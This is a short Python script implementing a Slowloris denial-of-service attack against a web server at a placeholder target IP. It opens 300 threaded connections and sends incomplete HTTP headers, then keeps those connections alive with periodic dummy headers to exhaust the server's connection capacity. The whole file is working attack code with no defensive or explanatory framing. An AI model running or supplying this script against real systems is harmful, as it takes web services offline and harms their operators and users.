import socket
import threading
import time

target = "TARGET IP"
port = 80
sockets = []

def slowloris():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    try:
        s.connect((target, port))
        s.send(b"GET / HTTP/1.1\r\n")
        s.send(b"Host: example.com\r\n")
        # Do NOT finish the headers
        sockets.append(s)
    except:
        pass

def keep_alive():
    while True:
        for s in list(sockets):
            try:
                s.send(b"X-a: keepalive\r\n")
            except:
                sockets.remove(s)
        time.sleep(10)

print("Launching Slowloris...")

# Create many half-open sockets
for _ in range(300):
    threading.Thread(target=slowloris).start()

# Maintain them open
keep_alive()
